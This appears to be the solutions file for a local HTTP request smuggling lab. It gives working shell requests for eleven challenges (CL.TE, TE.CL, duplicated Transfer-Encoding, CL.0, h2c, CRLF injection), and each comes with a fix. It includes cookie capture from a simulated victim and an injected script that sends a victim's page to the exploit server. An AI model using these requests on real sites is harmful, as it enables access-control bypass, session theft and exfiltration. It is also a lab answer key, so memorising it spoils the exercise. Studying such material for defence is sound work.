# Solutions · HTTP request smuggling (Poste Restante)

Spoilers. Flags are random for every new container, so this file shows the requests that get
each one. `tests/solve.py` does the same.

The old counter: `http://127.0.0.1:8540` · Exploit server: `http://localhost:8541` · The new counter: `http://127.0.0.1:8542`

Run this once, from the repository root. It defines the helpers and moves to a scratch folder.

```bash
C=127.0.0.1:8540; N=127.0.0.1:8542; E=http://localhost:8541
RAW="$PWD/labs/request-smuggling/scripts/raw.py"
cd "$(mktemp -d)"
r() { python3 "$RAW" "$@"; }
flag() { grep -o 'FLAG{[^}]*}' | sort -u; }
len() { python3 "$RAW" -c "$1" | cut -d' ' -f1; }
hex() { python3 "$RAW" -c "$1" | cut -d' ' -f3; }
next() { printf '%s' "GET $1 HTTP/1.1\r\nHost: $C\r\n\r\n"; }
clte() { local b="0\r\n\r\n$2"; printf '%s' "POST $1 HTTP/1.1\r\nHost: $C\r\nContent-Length: $(len "$b")\r\nTransfer-Encoding: chunked\r\n\r\n$b"; }
tecl() { local s; s=$(hex "$2"); printf '%s' "POST $1 HTTP/1.1\r\nHost: $C\r\nContent-Length: $(( ${#s} + 2 ))\r\n${3:-Transfer-Encoding: chunked}\r\n\r\n$s\r\n$2\r\n0\r\n\r\n"; }
ask() { curl -s -o /dev/null "$E/_/save" -d path=/x -d body=x; curl -s -o /dev/null "$E/_/deliver" -d "victim=$1" -d path=/x; sleep 8; }
```

`r HOST:PORT 'REQUEST' …` sends each request on a connection of its own, exactly as written
(`\r\n` is a line break), and says how the exchange ended. `len` and `hex` count the bytes
of a text. `next PATH` writes an ordinary GET. `clte PATH SMUGGLED` writes a POST whose
`Content-Length` covers everything and whose chunks end before `SMUGGLED`. `tecl PATH
SMUGGLED [CODING]` writes a POST with `SMUGGLED` inside one chunk and a `Content-Length` that
covers only the line with the chunk's size. `ask WHO` asks a customer to call in and waits
for the visit. `flag` keeps the flags of whatever is piped into it.

| # | Challenge | The disagreement | What gets it |
|---|-----------|------------------|--------------|
| 1 | The telegraph room | the counter checks one request per connection | two requests in one send |
| 2 | Who is at the terminal | the counter knows `X-Remote-User`, WSGI knows `HTTP_X_REMOTE_USER` | `X_Remote_User` |
| 3 | The dead-letter cupboard | counter: `Content-Length`. Letters: chunks | CL.TE |
| 4 | The cancelling stamp | counter: chunks. Stamps: `Content-Length` | TE.CL, with `Host: localhost` inside |
| 5 | The night safe | both read chunks, and believe different headers | `Transfer-Encoding` twice |
| 6 | The strongroom | nginx: `Content-Length`. The archive: no body at all | CL.0 |
| 7 | The queue display | nginx passes `Upgrade` on and stops reading | h2c |
| 8 | The counter's stamp | a header the counter adds, with a name nobody knows | a search that prints the next request |
| 9 | The board in the porch | CL.TE, and a board that keeps what it is sent | a note longer than my request |
| 10 | Bertrand's stamp book | TE.CL, and a page that prints `User-Agent` | a script in a smuggled header |
| 11 | The officer's desk | nginx writes the decoded address into the next request | a second request inside the address |

---

## 1 · The telegraph room

```bash
curl -s -o /dev/null -w '%{http_code}\n' "http://$C/telegrams/admin"
curl -s -o /dev/null -w '%{http_code} ' "http://$C/telegrams/" -o /dev/null "http://$C/telegrams/admin"; echo
r $C "$(next /telegrams/)$(next /telegrams/admin)" | flag
```

Alone, the back office is a 403 from the counter. But a telegram is taken down live: after
the first request of a connection the counter joins the customer to the telegraph room and
stands aside. Its rules were applied to the first request and to nothing after it.

The telegraph room ends every answer with `Connection: close`, so curl and a browser hang up
and come back on a new connection, which is checked again: the second line prints `200 403`.
But the telegraph room takes down whatever is already on the wire before it goes. The third
line writes both requests one after the other and sends them together. The counter reads the
first, and nobody but the telegraph room reads the second.

**Fix:** a proxy checks every request, not every connection. If a department needs a raw
connection, give it one for the upgrade it asked for and nothing else.

## 2 · Who is at the terminal

```bash
curl -s "http://$C/pensions/ledger" -H 'X-Remote-User: postmaster' | grep -o 'it says: <b>[^<]*'
curl -s "http://$C/pensions/ledger" -H 'X_Remote_User: postmaster' | flag
```

The ledger trusts `X-Remote-User`, and the counter removes that header from anything a
customer sends: the ledger still reads `nobody`. The ledger is a WSGI application, though,
and WSGI does not hand over headers. It hands over variables, `HTTP_X_REMOTE_USER` for this
one: capitals, and every dash an underscore. `X_Remote_User` becomes the same variable, and
the counter has never heard of it.

**Fix:** refuse or drop header names with underscores at the front (nginx does by default),
and do not let "only the proxy sets it" be the whole check: the ledger could ask where the
connection comes from, or share a secret with the staff terminal.

## 3 · The dead-letter cupboard

```bash
r $C "POST /letters/ HTTP/1.1\r\nHost: $C\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\nX" | tail -1
r $C "$(clte /letters/ G)" "$(next /letters/)" | grep -o 'Unrecognized method [A-Z]*'
r $C "$(clte /letters/ 'GET /letters/admin HTTP/1.1\r\nX-Ignore: X')" "$(next /letters/)" | flag
```

The first line is the probe. The counter goes by `Content-Length` and passes four bytes on,
`1`, a line break and `A`. The department reads chunks: a chunk of one byte, and then it
waits for the rest. Six seconds later the counter gives up: `[closed, 6.0 s]` and a 504.
That is CL.TE, found without leaving anything behind.

The second line proves it. The counter passes the whole body. The department stops at the
empty chunk and the `G` stays on the line, in front of the next request: `GGET`.

The third puts the beginning of a request there instead. The request line of the ordinary
GET that follows is glued to `X-Ignore: X` and becomes part of that header, its headers
become mine, and the department answers `/letters/admin` to whoever sent the GET.

**Fix:** a request with both headers is refused, or the counter removes `Content-Length`
and forwards the body as it read it. The same rule on both sides.

## 4 · The cancelling stamp

```bash
r $C "POST /stamps/ HTTP/1.1\r\nHost: $C\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX" | tail -1
r $C "$(tecl /stamps/ 'POST /stamps/admin HTTP/1.1\r\nContent-Length: 15\r\n\r\nx=1')" "$(next /stamps/)" | grep -o 'requests made for <code>[a-z]*'
r $C "$(tecl /stamps/ 'POST /stamps/admin HTTP/1.1\r\nHost: localhost\r\nContent-Length: 15\r\n\r\nx=1')" "$(next /stamps/)" | flag
```

The probe is the other one: an empty chunk, and a `Content-Length` one byte longer. The
counter reads chunks here and passes five bytes on. The department goes by `Content-Length`
and waits for the sixth: TE.CL.

So the smuggled request travels inside a chunk, and the outer `Content-Length` covers only
the line with the chunk's size. The department reads those few bytes as the body and takes
the chunk for the next request. That request says it has fifteen bytes of body. Only ten
follow it (`x=1`, a line break, `0`, two line breaks), so the department waits and takes
the other five from whoever comes next. Without that, it would answer at once, to nobody.

The back office then wants to be asked for `localhost`. A smuggled request brings its own
headers, so it says so.

**Fix:** as in challenge 3. And a back office that trusts the `Host` header trusts whoever
writes the request.

## 5 · The night safe

```bash
r $C "POST /savings/ HTTP/1.1\r\nHost: $C\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX" | tail -1
r $C "POST /savings/ HTTP/1.1\r\nHost: $C\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\nTransfer-encoding: cow\r\n\r\n0\r\n\r\nX" | tail -1
r $C "$(tecl /savings/ 'POST /savings/admin HTTP/1.1\r\nContent-Length: 15\r\n\r\nx=1' 'Transfer-Encoding: chunked\r\nTransfer-encoding: cow')" "$(next /savings/)" | flag
r $C "$(tecl /savings/ 'POST /savings/admin HTTP/1.1\r\nContent-Length: 15\r\n\r\nx=1' 'Transfer-Encoding: xchunked')" "$(next /savings/)" | flag
```

The first probe comes straight back: the counter and the department both read chunks. The
second has the header twice and takes six seconds. The counter believes the first
`Transfer-Encoding`, the department the last, and `cow` is no coding it knows, so it falls
back to `Content-Length`. From there it is challenge 4 again.

The last line is another spelling with the same effect: the counter is content with a value
that mentions `chunked`, the department wants exactly that word.

**Fix:** a `Transfer-Encoding` that is not exactly `chunked`, or that appears twice, is a
400 on both sides.

## 6 · The strongroom

```bash
S='GET /archive/admin HTTP/1.1\r\nX-Ignore: X'
r $N "POST /archive/circular-1987.txt HTTP/1.1\r\nHost: $N\r\nContent-Length: $(len "$S")\r\n\r\n$S" "GET /archive/ HTTP/1.1\r\nHost: $N\r\n\r\n" | flag
```

The new counter is an nginx and reads lengths the way the standard says. The archive behind
it hands out files, and a program that hands out files answers a POST without reading what
it carries. nginx keeps one connection to the archive open and uses it again (`keepalive 1`),
so the body of my POST is still there when the next request arrives, and it is read as the
beginning of that request. No `Transfer-Encoding` anywhere: CL.0.

**Fix:** the archive reads, or throws away, the body of every request before it looks for
the next one, or closes the connection after answering a request that had one.

## 7 · The queue display

```bash
curl -s -o /dev/null -w '%{http_code}\n' "http://$N/live/admin"
curl -s --http2 "http://$N/live/" "http://$N/live/admin" -w '\n[HTTP/%{http_version} %{http_code}]\n' | grep -o 'FLAG{[^}]*}\|\[HTTP.*\]'
```

The display in the hall keeps a connection open, so the location for `/live/` has the lines
people copy for WebSockets: `Upgrade` and `Connection` are passed on as the browser sent
them. The program behind is hypercorn, which also speaks HTTP/2 in clear text, h2c. curl
asks to switch (`Upgrade: h2c`), hypercorn answers `101 Switching Protocols`, and from then
on nginx moves bytes between the two without reading them. The second address travels down
that connection as HTTP/2 frames, and the rule for `/live/admin` never sees it.

**Fix:** pass `Upgrade` on only where there is a WebSocket, and write the value yourself:
`proxy_set_header Upgrade websocket`. Or do not let the server behind speak h2c.

## 8 · The counter's stamp

```bash
r $C "$(clte /parcels/ 'GET /parcels/admin HTTP/1.1\r\nX-Ignore: X')" "$(next /parcels/)" | grep -o 'the stamp on this one[^.]*'
PAD=$(head -c 600 /dev/zero | tr '\0' a)
r $C "$(clte /parcels/ 'POST /parcels/search HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 400\r\n\r\nq=')" "POST /parcels/ HTTP/1.1\r\nHost: $C\r\nContent-Length: 604\r\n\r\n$PAD\r\n\r\n" > leak.txt
grep -A12 'class="asked"' leak.txt
S=$(grep -o 'X-Hatch-[0-9a-f]*' leak.txt | head -1)
r $C "$(clte /parcels/ "GET /parcels/admin HTTP/1.1\r\n${S}: postmaster\r\nX-Ignore: X")" "$(next /parcels/)" | flag
```

Parcels is CL.TE like letters, but its back office answers that the counter's stamp on the
request says `customer`. The stamp is one of the headers the counter adds at the end of
every request. The smuggled request swallowed the next one, stamp included.

To read it, smuggle a search instead. Its `Content-Length` says 400 and its body is `q=`, so
the department takes the other 398 bytes from the next request on the line, as the counter
passed it on, and the search page prints them back as the number it could not find. The
next request is mine and has 600 bytes of padding, so there is enough of it. The padding
ends in a blank line: what is not swallowed is then a "request" the department refuses, and
it hangs up, which leaves the line clean.

The stamp is a header called `X-Hatch-` and six characters, different in every container.
Sent by a customer, the counter removes it. Smuggled, the counter never sees it. It goes
before `X-Ignore`, because the department believes the first stamp it finds.

**Fix:** besides the one for CL.TE: a secret that travels in every request is printed by the
first page that echoes its input. Sign what the counter adds, or check where the connection
comes from.

## 9 · The board in the porch

```bash
note() { r $C "$(clte /letters/ "POST /letters/notes HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: $1\r\n\r\nname=me&text=")" > /dev/null; ask agnes; }
note 500
curl -s "http://$C/letters/" | grep -m1 -A8 '<pre>GET'
for L in 600 700 800 900; do note $L; K=$(curl -s "http://$C/letters/" | grep -o 'pr_letters=[0-9a-f]\{32\}' | head -1); [ -n "$K" ] && break; done
echo "$L $K"
curl -s "http://$C/letters/box" -H "Cookie: $K" | flag
```

The same trick with a page that keeps what it is sent. The smuggled request pins a note on
the board, with `text=` last and a `Content-Length` longer than its body. The department
fills the rest from the next request on the line, and this time I make sure the next request
is Agnes's: I ask her to call in and ask for nothing at letters myself until she has.

With 500 the note is the first part of her request, and stops before the `Cookie` header.
Longer, and more of it shows. Too long, and the department waits for bytes her request does
not have: she gets a 504, nothing is pinned up, and the counter clears the line. The loop
closes in from below and stops when a whole cookie is on the board.

`HttpOnly` protects a cookie from scripts. This is her browser's own request, written out.

**Fix:** the one for CL.TE. Nothing in the letters department is wrong by itself.

## 10 · Bertrand's stamp book

```bash
curl -s "http://$C/stamps/" -A '<i>zqx</i>' | grep -o 'You are using: .*'
JS="<script>fetch(\"/stamps/book\").then(r=>r.text()).then(t=>navigator.sendBeacon(\"$E/book\",t))</script>"
curl -s -o /dev/null "$E/_/clear" -d ''
r $C "$(tecl /stamps/ "GET /stamps/ HTTP/1.1\r\nUser-Agent: $JS\r\nContent-Length: 15\r\n\r\nx=1")" > /dev/null
ask bertrand
curl -s "$E/_/state.json" | flag
```

The stamps page prints the visitor's `User-Agent` as it arrived. On its own that is a bug
nobody can use: no link makes somebody else's browser send a `User-Agent` of my choosing.

Stamps is TE.CL, so I can leave a whole request on the line: a GET for `/stamps/` whose
`User-Agent` is a script. It waits there, five bytes short. Bertrand's request supplies the
five bytes, and the answer to my request, script and all, goes to his browser as the page
he asked for. His cookie is `HttpOnly`, so the script does not read it. It fetches his stamp
book with it and sends the page to the exploit server.

**Fix:** escape what a page prints, headers included. And the one for TE.CL.

## 11 · The officer's desk

```bash
curl -s "http://$N/archive/circular-2019.txt"
P=$(curl -s -o /dev/null -w '%{redirect_url}' "http://$N/customs/declare" -d contents=Tea | grep -o 'CH[0-9A-F]*$')
curl -s "http://$N/customs/parcel/${P}%20HTTP/1.1%0d%0aX-Ignore:%20x" | grep -o 'Held[^<]*'
SECOND="POST /customs/admin/release HTTP/1.1\r\nHost: customs\r\nX-Real-IP: 127.0.0.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: $(len "parcel=$P")\r\n\r\nparcel=$P"
ADDRESS=$(python3 -c 'import sys, urllib.parse; print(urllib.parse.quote(sys.argv[1].replace("\\r\\n", "\r\n"), safe="/"))' "/customs/none HTTP/1.1\r\nHost: customs\r\n\r\n${SECOND}GET /customs/none")
curl -s -o /dev/null -w '%{http_code}\n' "http://$N$ADDRESS"
curl -s "http://$N/customs/parcel/$P" | flag
```

The circular in the archive says how a parcel is released: a POST to
`/customs/admin/release` with the parcel's number, from the officer's desk, which customs
recognises by `X-Real-IP: 127.0.0.1`. nginx refuses `/customs/admin` and writes `X-Real-IP`
itself.

The third line is the proof that something else is wrong. The address ends in an encoded
blank, `HTTP/1.1`, an encoded line break and a header, and customs still finds the parcel.
nginx passes customs the address as it decoded it (`proxy_pass http://customs$uri…`), so my
line break is a real one in the request customs receives: the request line ends where I
said, and the rest is mine to write.

So the address carries a request line of my own, a blank line, and then a whole second
request: the POST to the desk, with its own `X-Real-IP` and its own body. What nginx wrote
after my address (` HTTP/1.0`, its `Host`, its `X-Real-IP`) is tacked onto a third request
line I left open at the end. nginx's rule looked at one address and saw `/customs/none…`.
Customs saw three requests. The answer that comes back is the first one's, a 404, so the
only way to know is to look at the parcel.

**Fix:** `$request_uri` instead of `$uri`, or plain `proxy_pass http://customs;`. `$uri` is
the decoded path, and nothing sent to another server should be built from it.
